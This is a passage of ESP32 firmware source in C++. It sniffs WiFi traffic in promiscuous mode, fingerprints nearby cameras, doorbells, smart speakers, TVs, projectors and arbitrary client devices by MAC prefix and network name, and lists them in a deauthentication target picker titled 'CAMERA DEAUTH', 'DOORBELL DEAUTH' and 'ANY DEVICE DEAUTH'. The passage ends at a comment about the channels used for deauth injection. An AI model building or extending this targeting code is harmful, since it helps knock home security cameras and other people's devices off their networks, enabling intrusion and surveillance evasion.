      lower[index] = tolower(static_cast<unsigned char>(ssid[index]));
    if (strstr(lower, "doorbell") || strstr(lower, "door bell") ||
        strstr(lower, "chime"))
      return DeviceClass::Doorbell;
    if (strstr(lower, "baby") || strstr(lower, "nanit") ||
        strstr(lower, "ibaby") || strstr(lower, "monitor") ||
        strstr(lower, "cubo") || strstr(lower, "owlet") ||
        strstr(lower, "miku") || strstr(lower, "nursery"))
      return DeviceClass::BabyMonitor;
    // Voice-assistant / smart-speaker setup-AP names. Specific tokens only, so
    // an ordinary "Nest Cam" SSID stays a camera and a plain "Amazon" network
    // name does not sweep in Fire TVs.
    if (strstr(lower, "echo") || strstr(lower, "alexa") ||
        strstr(lower, "sonos") || strstr(lower, "homepod") ||
        strstr(lower, "google home") || strstr(lower, "googlehome") ||
        strstr(lower, "nest audio") || strstr(lower, "nest mini") ||
        strstr(lower, "nest hub"))
      return DeviceClass::Listening;
    // Smart TV / streaming setup-AP names. Specific tokens so an ordinary home
    // SSID is not swept in.
    if (strstr(lower, "roku") || strstr(lower, "vizio") ||
        strstr(lower, "fire tv") || strstr(lower, "firetv") ||
        strstr(lower, "fire-tv") || strstr(lower, "chromecast") ||
        strstr(lower, "google cast") || strstr(lower, "googlecast") ||
        strstr(lower, "apple tv") || strstr(lower, "appletv") ||
        strstr(lower, "android tv") || strstr(lower, "smart tv") ||
        strstr(lower, "samsung tv") || strstr(lower, "lg tv") ||
        strstr(lower, "bravia") || strstr(lower, "webos"))
      return DeviceClass::Tv;
    // Projector / wireless-presentation / screen-cast setup-AP names. Brand
    // tokens plus the common casting-dongle names. Catches projectors that
    // broadcast a mirroring AP even when they have no dedicated OUI (Epson,
    // Optoma, generic EZCast/Miracast units). Specific tokens only, so an
    // ordinary home SSID is not swept in.
    if (strstr(lower, "projector") || strstr(lower, "epson") ||
        strstr(lower, "benq") || strstr(lower, "instashow") ||
        strstr(lower, "optoma") || strstr(lower, "viewsonic") ||
        strstr(lower, "infocus") || strstr(lower, "christie") ||
        strstr(lower, "clickshare") || strstr(lower, "barco") ||
        strstr(lower, "wepresent") || strstr(lower, "wipg") ||
        strstr(lower, "screenbeam") || strstr(lower, "airtame") ||
        strstr(lower, "airmedia") || strstr(lower, "ezcast") ||
        strstr(lower, "mirascreen") || strstr(lower, "anycast") ||
        strstr(lower, "miracast") || strstr(lower, "wecast"))
      return DeviceClass::Projector;
  }
  return cls;
}

CameraVendor vendorFromMac(const uint8_t* address) {
  if ((address[0] & 0x01) != 0)
    return CameraVendor::Unknown;
  const uint32_t prefix = (static_cast<uint32_t>(address[0]) << 16) |
                          (static_cast<uint32_t>(address[1]) << 8) |
                          address[2];
  for (const CameraOui& entry : CAMERA_OUIS) {
    if (entry.prefix == prefix)
      return entry.vendor;
  }
  return CameraVendor::Unknown;
}

CameraVendor vendorFromSsid(const char* ssid) {
  char lower[33]{};
  size_t index = 0;
  for (; index < sizeof(lower) - 1 && ssid[index] != '\0'; index++)
    lower[index] = tolower(static_cast<unsigned char>(ssid[index]));

  if (strstr(lower, "ring")) return CameraVendor::Ring;
  if (strstr(lower, "blink")) return CameraVendor::Blink;
  if (strstr(lower, "nest")) return CameraVendor::Nest;
  if (strstr(lower, "arlo")) return CameraVendor::Arlo;
  if (strstr(lower, "wyze")) return CameraVendor::Wyze;
  if (strstr(lower, "reolink")) return CameraVendor::Reolink;
  if (strstr(lower, "hikvision")) return CameraVendor::Hikvision;
  if (strstr(lower, "dahua")) return CameraVendor::Dahua;
  if (strstr(lower, "amcrest")) return CameraVendor::Amcrest;
  if (strstr(lower, "eufy")) return CameraVendor::Eufy;
  if (strstr(lower, "axis")) return CameraVendor::Axis;
  if (strstr(lower, "nanit")) return CameraVendor::Nanit;
  if (strstr(lower, "ibaby")) return CameraVendor::iBaby;
  if (strstr(lower, "sonos")) return CameraVendor::Sonos;
  if (strstr(lower, "roku")) return CameraVendor::Roku;
  if (strstr(lower, "vizio")) return CameraVendor::Vizio;
  if (strstr(lower, "fire tv") || strstr(lower, "firetv") ||
      strstr(lower, "fire-tv") || strstr(lower, "echo") ||
      strstr(lower, "alexa"))
    return CameraVendor::Amazon;
  if (strstr(lower, "chromecast") || strstr(lower, "google cast") ||
      strstr(lower, "googlecast") || strstr(lower, "google home") ||
      strstr(lower, "googlehome") || strstr(lower, "google-home"))
    return CameraVendor::Google;
  if (strstr(lower, "projector") || strstr(lower, "epson") ||
      strstr(lower, "benq") || strstr(lower, "instashow") ||
      strstr(lower, "optoma") || strstr(lower, "viewsonic") ||
      strstr(lower, "infocus") || strstr(lower, "christie") ||
      strstr(lower, "clickshare") || strstr(lower, "barco") ||
      strstr(lower, "wepresent") || strstr(lower, "wipg") ||
      strstr(lower, "screenbeam") || strstr(lower, "airtame") ||
      strstr(lower, "airmedia") || strstr(lower, "ezcast") ||
      strstr(lower, "mirascreen") || strstr(lower, "anycast") ||
      strstr(lower, "miracast") || strstr(lower, "wecast"))
    return CameraVendor::Projector;
  return CameraVendor::Unknown;
}

bool buttonDown(Switches& button) {
  return button.isDown();
}

void releaseButton(Switches& button) {
  while (buttonDown(button)) {
    button.justPressed();
    delay(5);
  }
  button.justPressed();
}

void releaseControls() {
#ifdef SINGLE_BUTTON_NAV
  releaseButton(c_btn);           // only the BOOT button exists on the dongle
#else
  releaseButton(u_btn);
  releaseButton(d_btn);
  releaseButton(l_btn);
  releaseButton(r_btn);
  releaseButton(c_btn);
#endif
}

void formatAddress(const uint8_t* address, char* output, size_t outputSize) {
  snprintf(output, outputSize, "%02X:%02X:%02X:%02X:%02X:%02X",
           address[0], address[1], address[2], address[3], address[4],
           address[5]);
}

bool validUnicastAddress(const uint8_t* address);

void updateResult(const uint8_t* address, CameraVendor vendor,
                  const char* ssid, const char* evidence, int8_t rssi,
                  uint8_t channel, uint8_t confidence,
                  DeviceClass cls = DeviceClass::Camera,
                  const uint8_t* bssid = nullptr) {
  if (!results) return;  // run() allocates the store before scanning starts
  char formattedAddress[18]{};
  formatAddress(address, formattedAddress, sizeof(formattedAddress));

  portENTER_CRITICAL(&resultMux);
  uint8_t index = resultCount;
  for (uint8_t current = 0; current < resultCount; current++) {
    if (memcmp(results[current].address, formattedAddress,
               sizeof(results[current].address)) == 0) {
      index = current;
      break;
    }
  }
  if (index == resultCount && resultCount < MAX_RESULTS)
    resultCount++;
  if (index < MAX_RESULTS) {
    strlcpy(results[index].address, formattedAddress,
            sizeof(results[index].address));
    memcpy(results[index].addressBytes, address,
           sizeof(results[index].addressBytes));
    if (bssid && validUnicastAddress(bssid)) {
      memcpy(results[index].bssid, bssid, sizeof(results[index].bssid));
      results[index].hasBssid = true;
    }
    if (confidence >= results[index].confidence) {
      strlcpy(results[index].vendor, vendorName(vendor),
              sizeof(results[index].vendor));
      strlcpy(results[index].evidence, evidence,
              sizeof(results[index].evidence));
      results[index].confidence = confidence;
    }
    if (ssid && ssid[0] != '\0')
      strlcpy(results[index].ssid, ssid, sizeof(results[index].ssid));
    // A non-camera class is a specific role signal (dedicated baby-monitor OUI
    // or a doorbell/baby SSID); let it upgrade a prior plain-camera guess, but
    // never downgrade a known doorbell/baby back to camera.
    if (cls != DeviceClass::Camera)
      results[index].deviceClass = static_cast<uint8_t>(cls);
    results[index].rssi = rssi;
    // Pin the channel to associated-frame sightings: an off-channel probe
    // request (broadcast BSSID, which is not stored) must not drag the stored
    // channel onto a band the device is only scanning past. Update when this
    // sighting carried a real BSSID, or the record has no BSSID fix yet.
    if ((bssid && validUnicastAddress(bssid)) || !results[index].hasBssid)
      results[index].channel = channel;
    results[index].lastSeen = millis();
    resultRevision++;
  }
  portEXIT_CRITICAL(&resultMux);
}

bool validUnicastAddress(const uint8_t* address) {
  if ((address[0] & 0x01) != 0)
    return false;
  bool allZero = true;
  for (uint8_t index = 0; index < 6; index++) {
    if (address[index] != 0) {
      allZero = false;
      break;
    }
  }
  return !allZero;
}

bool knownEufyNetwork(const uint8_t* bssid) {
  for (uint8_t index = 0; index < eufyNetworkCount; index++) {
    if (memcmp(eufyNetworks[index], bssid, 6) == 0)
      return true;
  }
  return false;
}

void rememberEufyNetwork(const uint8_t* bssid) {
  if (!validUnicastAddress(bssid) || knownEufyNetwork(bssid) ||
      eufyNetworkCount >= MAX_EUFY_NETWORKS)
    return;
  memcpy(eufyNetworks[eufyNetworkCount++], bssid, 6);
}

bool readSsid(const uint8_t* payload, uint16_t length, char* ssid,
              size_t ssidSize, bool* hidden) {
  // Beacon and probe response fixed fields end at byte 36.
  *hidden = false;
  uint16_t offset = 36;
  while (offset + 2 <= length) {
    const uint8_t id = payload[offset];
    const uint8_t fieldLength = payload[offset + 1];
    offset += 2;
    if (offset + fieldLength > length)
      return false;
    if (id == 0) {
      const size_t copied = min(static_cast<size_t>(fieldLength), ssidSize - 1);
      memcpy(ssid, payload + offset, copied);
      ssid[copied] = '\0';
      bool onlyNulls = copied > 0;
      for (size_t index = 0; index < copied; index++) {
        if (ssid[index] != '\0') {
          onlyNulls = false;
          break;
        }
      }
      *hidden = copied == 0 || onlyNulls;
      if (*hidden)
        ssid[0] = '\0';
      return true;
    }
    offset += fieldLength;
  }
  return false;
}

// Authoritative operating channel from a beacon / probe-response DS Parameter
// Set (IE id 3). Returns 0 when absent, so the caller falls back to the RX
// channel. The fixed 802.11 mgmt header + fixed fields end at byte 36.
uint8_t readDsChannel(const uint8_t* payload, uint16_t length) {
  uint16_t offset = 36;
  while (offset + 2 <= length) {
    const uint8_t id = payload[offset];
    const uint8_t fieldLength = payload[offset + 1];
    offset += 2;
    if (offset + fieldLength > length)
      break;
    if (id == 3 && fieldLength >= 1)
      return payload[offset];
    offset += fieldLength;
  }
  return 0;
}

// Upsert one AP into the beacon-sourced table (by BSSID). Runs in the WiFi-task
// promiscuous callback, so it takes the same lock updateResult() uses.
void noteApInfo(const uint8_t* bssid, uint8_t channel, const char* ssid) {
  if (!validUnicastAddress(bssid) || channel == 0)
    return;
  portENTER_CRITICAL(&resultMux);
  uint8_t index = apInfoCount;
  for (uint8_t i = 0; i < apInfoCount; i++) {
    if (memcmp(apInfoTable[i].bssid, bssid, 6) == 0) { index = i; break; }
  }
  if (index == apInfoCount) {
    if (apInfoCount >= MAX_AP_INFO) { portEXIT_CRITICAL(&resultMux); return; }
    apInfoCount++;
    memcpy(apInfoTable[index].bssid, bssid, 6);
    apInfoTable[index].ssid[0] = '\0';
  }
  apInfoTable[index].channel = channel;
  if (ssid && ssid[0])
    strlcpy(apInfoTable[index].ssid, ssid, sizeof(apInfoTable[index].ssid));
  portEXIT_CRITICAL(&resultMux);
}

// Look up an AP's authoritative channel + name by BSSID. Main-task reader.
bool lookupApInfo(const uint8_t* bssid, uint8_t& outChannel, char* outSsid,
                  size_t ssidSize) {
  bool found = false;
  portENTER_CRITICAL(&resultMux);
  for (uint8_t i = 0; i < apInfoCount; i++) {
    if (memcmp(apInfoTable[i].bssid, bssid, 6) == 0) {
      outChannel = apInfoTable[i].channel;
      if (outSsid && ssidSize)
        strlcpy(outSsid, apInfoTable[i].ssid, ssidSize);
      found = true;
      break;
    }
  }
  portEXIT_CRITICAL(&resultMux);
  return found;
}

void correlateEufyClient(const uint8_t* payload, uint16_t length,
                         uint8_t frameType, uint16_t frameControl,
                         int8_t rssi, uint8_t channel) {
  if (length < 24)
    return;

  const uint8_t* bssid = nullptr;
  const uint8_t* station = nullptr;
  if (frameType == 0) {
    // Management frames use Addr2 as transmitter and Addr3 as BSSID.
    bssid = payload + 16;
    station = payload + 10;
    // For AP-to-client responses Addr2 is the BSSID and Addr1 is the client.
    if (memcmp(station, bssid, 6) == 0 && validUnicastAddress(payload + 4) &&
        memcmp(payload + 4, bssid, 6) != 0)
      station = payload + 4;
  }
  else if (frameType == 2) {
    const bool toDs = (frameControl & 0x0100) != 0;
    const bool fromDs = (frameControl & 0x0200) != 0;
    if (toDs && !fromDs) {
      bssid = payload + 4;
      station = payload + 10;
    }
    else if (!toDs && fromDs) {
      bssid = payload + 10;
      station = payload + 4;
    }
  }

  if (bssid && station && knownEufyNetwork(bssid) &&
      memcmp(station, bssid, 6) != 0 && validUnicastAddress(station)) {
    updateResult(station, CameraVendor::Eufy, "<hidden>",
                 "HomeBase link", rssi, channel, CONFIDENCE_HIGH,
                 DeviceClass::Camera, bssid);
  }
}

void promiscuousCallback(void* buffer, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA)
    return;

  const auto* packet = static_cast<wifi_promiscuous_pkt_t*>(buffer);
  const uint8_t* payload = packet->payload;
  const uint16_t length = packet->rx_ctrl.sig_len;
  if (length < 24)
    return;

  const uint16_t frameControl = payload[0] |
      (static_cast<uint16_t>(payload[1]) << 8);
  const uint8_t frameType = (frameControl >> 2) & 0x03;
  const uint8_t subtype = (frameControl >> 4) & 0x0F;
  const uint8_t* address1 = payload + 4;
  const uint8_t* transmitter = payload + 10;  // Address 2
  const uint8_t* address3 = payload + 16;
  const uint8_t* bssid = nullptr;
  const uint8_t* station = nullptr;

  if (frameType == 0) {
    bssid = address3;
    if (memcmp(transmitter, bssid, 6) != 0)
      station = transmitter;
    else if (validUnicastAddress(address1) && memcmp(address1, bssid, 6) != 0)
      station = address1;
  }
  else if (frameType == 2) {
    const bool toDs = (frameControl & 0x0100) != 0;
    const bool fromDs = (frameControl & 0x0200) != 0;
    if (toDs && !fromDs) {
      bssid = address1;
      station = transmitter;
    }
    else if (!toDs && fromDs) {
      bssid = transmitter;
      station = address1;
    }
  }

  const CameraVendor ouiVendor = vendorFromMac(transmitter);
  if (ouiVendor != CameraVendor::Unknown) {
    updateResult(transmitter, ouiVendor, nullptr,
                 ouiVendor == CameraVendor::Eufy ? "Eufy OUI" : "IEEE OUI",
                 packet->rx_ctrl.rssi, packet->rx_ctrl.channel,
                 CONFIDENCE_MEDIUM, vendorClass(ouiVendor), bssid);
  }

  // Downlink data and management responses place a client in Address 1, so
  // checking only the transmitter would miss a quiet camera receiving data.
  if (station && memcmp(station, transmitter, 6) != 0) {
    const CameraVendor stationVendor = vendorFromMac(station);
    if (stationVendor != CameraVendor::Unknown) {
      updateResult(station, stationVendor, nullptr,
                   stationVendor == CameraVendor::Eufy ? "Eufy OUI" : "IEEE OUI",
                   packet->rx_ctrl.rssi, packet->rx_ctrl.channel,
                   CONFIDENCE_MEDIUM, vendorClass(stationVendor), bssid);
    }
  }

  // "Any Device" fallback: record EVERY client<->AP pairing regardless of
  // vendor, so an operator can target a device that no OUI/SSID can fingerprint
  // (e.g. a Fire TV / camera using a randomized "private" MAC). Only runs in
  // FILTER_ALL mode, so the normal fingerprint menus stay clean. Known-vendor
  // stations are left to the blocks above (keeping their real class/vendor);
  // this adds only the otherwise-unidentified ones, as the neutral Other class.
  if (activeFilter == FILTER_ALL && station && bssid &&
      validUnicastAddress(station) && validUnicastAddress(bssid) &&
      memcmp(station, bssid, 6) != 0 &&
      vendorFromMac(station) == CameraVendor::Unknown) {
    updateResult(station, CameraVendor::Unknown, nullptr, "Station",
                 packet->rx_ctrl.rssi, packet->rx_ctrl.channel,
                 CONFIDENCE_LOW, DeviceClass::Other, bssid);
  }

  // SSIDs are only present in beacon (8) and probe-response (5) frames.
  if (frameType == 0 && (subtype == 8 || subtype == 5) && length >= 38) {
    char ssid[33]{};
    bool hidden = false;
    if (readSsid(payload, length, ssid, sizeof(ssid), &hidden)) {
      const uint8_t* bssid = payload + 16;
      const CameraVendor bssidVendor = vendorFromMac(bssid);
      // Record EVERY AP (real DS-Parameter-Set channel + name) so a client on a
      // plain home network can still be resolved to its authoritative channel.
      uint8_t apChannel = readDsChannel(payload, length);
      if (apChannel == 0 || apChannel > 177)
        apChannel = packet->rx_ctrl.channel;
      noteApInfo(bssid, apChannel, hidden ? "" : ssid);
      const CameraVendor ssidVendor = hidden ? CameraVendor::Unknown :
          vendorFromSsid(ssid);
      if (hidden && (ouiVendor == CameraVendor::Eufy ||
                     bssidVendor == CameraVendor::Eufy)) {
        rememberEufyNetwork(bssid);
        updateResult(bssid, CameraVendor::Eufy, "<hidden>", "Hidden+OUI",
                     packet->rx_ctrl.rssi, apChannel,
                     CONFIDENCE_HIGH, DeviceClass::Camera, bssid);
      }
      // A known brand SSID, OR a generic doorbell/baby-monitor name even with
      // no recognizable brand, registers the AP so the doorbell/baby menus can
      // surface it. classify() decides the role from the SSID text.
      const DeviceClass ssidClass = hidden ? DeviceClass::Camera :
          classify(ssidVendor, ssid);
      if (ssidVendor != CameraVendor::Unknown ||
          ssidClass != DeviceClass::Camera) {
        updateResult(bssid, ssidVendor, ssid,
                     ssidClass == DeviceClass::Doorbell ? "SSID doorbell" :
                     (ssidClass == DeviceClass::BabyMonitor ? "SSID baby" :
                      "SSID pattern"),
                     packet->rx_ctrl.rssi, apChannel,
                     CONFIDENCE_MEDIUM, ssidClass, bssid);
      }
    }
  }

  correlateEufyClient(payload, length, frameType, frameControl,
                      packet->rx_ctrl.rssi, packet->rx_ctrl.channel);
}

bool classPasses(uint8_t deviceClass) {
  switch (activeFilter) {
    case FILTER_DOORBELL:
      return deviceClass == static_cast<uint8_t>(DeviceClass::Doorbell);
    case FILTER_BABY:
      // Baby-monitor deauth has been removed. This filter is no longer launched
      // by any menu; if it is ever reached it lists nothing, so no baby monitor
      // can be picked as a target.
      return false;
    case FILTER_LISTENING:
      return deviceClass == static_cast<uint8_t>(DeviceClass::Listening);
    case FILTER_TV:
      return deviceClass == static_cast<uint8_t>(DeviceClass::Tv);
    case FILTER_PROJECTOR:
      return deviceClass == static_cast<uint8_t>(DeviceClass::Projector);
    case FILTER_ALL:
      // Fingerprint-free: show every device on every AP. A fingerprinted baby
      // monitor is still hidden here, and the plan builders drop any
      // baby-classed device, so the baby-monitor guard holds in this mode too.
      return deviceClass != static_cast<uint8_t>(DeviceClass::BabyMonitor);
    case FILTER_CAMERAS_ALL:
    default:
      // Every camera-type candidate (cameras, doorbells); the listening, TV,
      // projector, and neutral (Amazon-by-OUI) classes have their own menus /
      // vendor mode. Baby monitors are excluded too: with baby-monitor deauth
      // removed, a baby device must never surface in this deauth picker where
      // it could be selected or swept into an all-found / this-AP plan.
      return deviceClass != static_cast<uint8_t>(DeviceClass::Listening) &&
             deviceClass != static_cast<uint8_t>(DeviceClass::Tv) &&
             deviceClass != static_cast<uint8_t>(DeviceClass::Projector) &&
             deviceClass != static_cast<uint8_t>(DeviceClass::BabyMonitor) &&
             deviceClass != static_cast<uint8_t>(DeviceClass::Other);
  }
}

// Copies only the results matching the active class filter into the snapshot,
// returning the filtered count. All UI and plan code works off this view, so
// navigation bounds and "all brand" grouping stay inside the chosen class.
uint8_t copyResults(Detection* output) {
  if (!results || !output) return 0;
  uint8_t out = 0;
  portENTER_CRITICAL(&resultMux);
  for (uint8_t i = 0; i < resultCount && out < MAX_RESULTS; i++) {
    // FILTER_AMAZON is vendor-scoped (any Amazon device, regardless of class);
    // every other filter is device-class scoped.
    const bool pass = (activeFilter == FILTER_AMAZON)
                          ? (strcmp(results[i].vendor, "Amazon") == 0)
                          : classPasses(results[i].deviceClass);
    if (pass)
      output[out++] = results[i];
  }
  portEXIT_CRITICAL(&resultMux);
  return out;
}

void resetResults() {
  if (!ensureBuffers()) return;
  portENTER_CRITICAL(&resultMux);
  memset(results, 0, sizeof(Detection) * MAX_RESULTS);
  resultCount = 0;
  memset(eufyNetworks, 0, sizeof(eufyNetworks));
  eufyNetworkCount = 0;
  apInfoCount = 0;   // drop the previous run's beacon-sourced AP table
  resultRevision++;
  portEXIT_CRITICAL(&resultMux);
}

void drawHeader() {
  display_obj.tft.fillRect(0, 0, nbScreenW(), HEADER_HEIGHT, TFT_NAVY);
  display_obj.tft.setTextDatum(TC_DATUM);
  display_obj.tft.setTextSize(1);
  display_obj.tft.setTextColor(TFT_CYAN, TFT_NAVY);
  display_obj.tft.drawString(activeTitle, nbScreenW() / 2, 4, 1);
  display_obj.tft.setTextDatum(TL_DATUM);
}

// Red-header title for the deauth picker, matching the launching menu.
const char* deauthTitle() {
  switch (activeFilter) {
    case FILTER_DOORBELL:  return "DOORBELL DEAUTH";
    case FILTER_BABY:      return "BABY CAM DEAUTH";
    case FILTER_LISTENING: return "LISTENER DEAUTH";
    case FILTER_TV:        return "SMART TV DEAUTH";
    case FILTER_AMAZON:    return "AMAZON DEAUTH";
    case FILTER_PROJECTOR: return "PROJECTOR DEAUTH";
    case FILTER_ALL:       return "ANY DEVICE DEAUTH";
    default:               return "CAMERA DEAUTH";
  }
}

// Set the active class filter and the passive-list header title for this run.
void applyFilter(uint8_t f) {
  activeFilter = f;
  const char* t;
  switch (f) {
    case FILTER_DOORBELL:  t = "DOORBELL SCAN"; break;
    case FILTER_BABY:      t = "BABY CAM SCAN"; break;
    case FILTER_LISTENING: t = "LISTENING DEVS"; break;
    case FILTER_TV:        t = "SMART TV SCAN"; break;
    case FILTER_AMAZON:    t = "AMAZON DEVICES"; break;
    case FILTER_PROJECTOR: t = "PROJECTOR SCAN"; break;
    case FILTER_ALL:       t = "ALL DEVICES"; break;
    default:               t = "CAMERA CANDIDATES"; break;
  }
  strlcpy(activeTitle, t, sizeof(activeTitle));
}

void drawList(uint8_t selected) {
  const uint8_t count = copyResults(uiSnapshot);
  display_obj.tft.fillScreen(TFT_BLACK);
  drawHeader();
  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.setCursor(2, 18);
  #ifdef SINGLE_BUTTON_NAV
    display_obj.tft.printf("Found:%u Ch:%u", count, scanChannel);
  #else
    display_obj.tft.printf("Found:%u Ch:%u R:detail", count, scanChannel);
  #endif

  uint8_t start = 0;
  if (selected >= VISIBLE_ROWS)
    start = selected - VISIBLE_ROWS + 1;
  for (uint8_t row = 0; row < VISIBLE_ROWS; row++) {
    const uint8_t index = start + row;
    if (index >= count) break;
    const int16_t y = ROW_START_Y + row * ROW_HEIGHT;
    const bool highlighted = index == selected;
    const uint16_t background = highlighted ? TFT_CYAN : TFT_BLACK;
    const uint16_t foreground = highlighted ? TFT_BLACK : TFT_CYAN;
    display_obj.tft.fillRect(0, y, nbScreenW(), ROW_HEIGHT - 1, background);
    display_obj.tft.setTextColor(foreground, background);
    display_obj.tft.setViewport(2, y, nbScreenW() - 4, ROW_HEIGHT - 1);
    display_obj.tft.setCursor(0, 2);
    const char confidence = uiSnapshot[index].confidence >= CONFIDENCE_HIGH ?
        'H' : (uiSnapshot[index].confidence >= CONFIDENCE_MEDIUM ? 'M' : 'L');
    // "All Devices" scan: label the row with the AP network name so the
    // operator can see which network each device sits on (vendor is usually
    // Unknown for a raw station). Other modes keep the vendor label.
    const char* rowLabel = uiSnapshot[index].vendor;
    char apName[20] = {0};
    uint8_t apCh = 0;
    if (activeFilter == FILTER_ALL && uiSnapshot[index].hasBssid &&
        lookupApInfo(uiSnapshot[index].bssid, apCh, apName, sizeof(apName)) &&
        apName[0])
      rowLabel = apName;
    display_obj.tft.printf("%d %s [%c]", uiSnapshot[index].rssi,
                           rowLabel, confidence);
    display_obj.tft.resetViewport();
  }
  display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  display_obj.tft.setCursor(2, nbScreenH() - 9);
  #ifdef SINGLE_BUTTON_NAV
    display_obj.tft.print(F("Tap:next  Hold:exit"));
  #else
    display_obj.tft.print(F("Center: exit"));
  #endif
}

void drawDetail(uint8_t selected) {
  const uint8_t count = copyResults(uiSnapshot);
  if (count == 0 || selected >= count) {
    drawList(0);
    return;
  }
  const Detection& item = uiSnapshot[selected];
  // Resolve the device's AP (network name + authoritative beacon channel) so the
  // detail view shows which network it is on -- the key cue for picking your own.
  char apName[20] = {0};
  uint8_t apCh = 0;
  const bool haveAp = item.hasBssid &&
      lookupApInfo(item.bssid, apCh, apName, sizeof(apName));
  const uint8_t showCh = (haveAp && apCh) ? apCh : item.channel;
  display_obj.tft.fillScreen(TFT_BLACK);
  drawHeader();
  display_obj.tft.setTextColor(TFT_YELLOW, TFT_BLACK);
  display_obj.tft.drawString(item.vendor, 2, 20, 1);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.drawString(item.address, 2, 34, 1);
  display_obj.tft.drawString(String(item.rssi) + " dBm  Ch " +
      showCh, 2, 48, 1);
  display_obj.tft.drawString(String("Seen ") +
      ((millis() - item.lastSeen) / 1000) + "s ago", 2, 62, 1);
  display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
  display_obj.tft.setCursor(2, 76);
  display_obj.tft.printf("%s: %s",
      item.confidence >= CONFIDENCE_HIGH ? "High" :
      (item.confidence >= CONFIDENCE_MEDIUM ? "Medium" : "Low"),
      item.evidence);
  display_obj.tft.setViewport(2, 89, nbScreenW() - 4, 13);
  display_obj.tft.setCursor(0, 2);
  display_obj.tft.print(item.ssid[0] ? item.ssid :
      (haveAp && apName[0] ? apName : "SSID not observed"));
  display_obj.tft.resetViewport();
  display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  display_obj.tft.setCursor(2, nbScreenH() - 9);
  display_obj.tft.print(F("Left:list Center:exit"));
}

void showError(const char* message) {
  display_obj.tft.fillScreen(TFT_BLACK);
  drawHeader();
  display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
  display_obj.tft.setTextWrap(true);
  display_obj.tft.setCursor(4, 28);
  display_obj.tft.print(message);
  display_obj.tft.setTextWrap(false);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.setCursor(4, nbScreenH() - 12);
  display_obj.tft.print(F("Center: exit"));
}

esp_err_t startPassiveScan() {
  // Arduino's WiFi wrapper owns the IDF initialization lifecycle on this
  // target. No association is attempted; promiscuous receive is the only mode.
  WiFi.disconnect(true);
  WiFi.mode(WIFI_OFF);
  delay(20);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false);

  wifi_promiscuous_filter_t filter{};
  filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT |
                       WIFI_PROMIS_FILTER_MASK_DATA;
  esp_err_t error = esp_wifi_set_promiscuous_filter(&filter);
  if (error == ESP_OK)
    error = esp_wifi_set_promiscuous_rx_cb(promiscuousCallback);
  #if defined(SOC_WIFI_SUPPORT_5G) && SOC_WIFI_SUPPORT_5G
    // Let the radio tune to 5 GHz channels during the passive scan; without
    // AUTO band mode esp_wifi_set_channel() to ch 36+ fails silently and the
    // scan stays stuck on 2.4 GHz, so 5 GHz cameras/TVs are never discovered.
    esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
  #endif
  if (error == ESP_OK)
    error = esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
  if (error == ESP_OK)
    error = esp_wifi_set_promiscuous(true);
  scanChannelIdx = 0;
  scanChannel = 1;
  return error;
}

void stopPassiveScan() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.disconnect(true);
  WiFi.mode(WIFI_OFF);
  delay(20);
}

void drawDeauthList(uint8_t selected) {
  const uint8_t count = copyResults(uiSnapshot);
  display_obj.tft.fillScreen(TFT_BLACK);
  display_obj.tft.fillRect(0, 0, nbScreenW(), HEADER_HEIGHT, TFT_RED);
  display_obj.tft.setTextDatum(TC_DATUM);
  display_obj.tft.setTextSize(1);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_RED);
  display_obj.tft.drawString(deauthTitle(), nbScreenW() / 2, 4, 1);
  display_obj.tft.setTextDatum(TL_DATUM);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.setCursor(2, 18);
  display_obj.tft.printf("Found:%u Ch:%u", count, scanChannel);

  uint8_t start = 0;
  if (selected >= VISIBLE_ROWS)
    start = selected - VISIBLE_ROWS + 1;
  for (uint8_t row = 0; row < VISIBLE_ROWS; row++) {
    const uint8_t index = start + row;
    if (index >= count) break;
    const int16_t y = ROW_START_Y + row * ROW_HEIGHT;
    const bool highlighted = index == selected;
    const uint16_t background = highlighted ? TFT_RED : TFT_BLACK;
    const uint16_t foreground = highlighted ? TFT_WHITE : TFT_RED;
    display_obj.tft.fillRect(0, y, nbScreenW(), ROW_HEIGHT - 1, background);
    display_obj.tft.setTextColor(foreground, background);
    display_obj.tft.setViewport(2, y, nbScreenW() - 4, ROW_HEIGHT - 1);
    display_obj.tft.setCursor(0, 2);
    const char confidence = uiSnapshot[index].confidence >= CONFIDENCE_HIGH ?
        'H' : (uiSnapshot[index].confidence >= CONFIDENCE_MEDIUM ? 'M' : 'L');
    // In "Any Device" mode label each row with its AP's network name (not the
    // vendor, which is usually Unknown) so the operator can pick a device on
    // their own network.
    const char* rowLabel = uiSnapshot[index].vendor;
    char apName[20] = {0};
    uint8_t apCh = 0;
    if (activeFilter == FILTER_ALL && uiSnapshot[index].hasBssid &&
        lookupApInfo(uiSnapshot[index].bssid, apCh, apName, sizeof(apName)) &&
        apName[0])
      rowLabel = apName;
    display_obj.tft.printf("%d %s [%c]%s", uiSnapshot[index].rssi,
                           rowLabel, confidence,
                           uiSnapshot[index].hasBssid ? "" : " ?");
    display_obj.tft.resetViewport();
  }
  display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  display_obj.tft.setCursor(2, nbScreenH() - 9);
  #ifdef SINGLE_BUTTON_NAV
    display_obj.tft.print(F("Tap:next  Hold:pick/exit"));
  #else
    display_obj.tft.print(F("U/D:move  R:pick  C:exit"));
  #endif
}

// A channel we can tune to and inject a deauth on. The firmware is dual-band
// (dual_band_channels covers 2.4 GHz 1-14 and 5 GHz 32-177), so a target seen
// on 5 GHz must NOT be rejected the way the original 2.4 GHz-only code did --
// that silently produced an empty plan for a 5 GHz device, so a targeted deauth
// "did nothing" while a whole-AP broadcast on the same channel still worked.
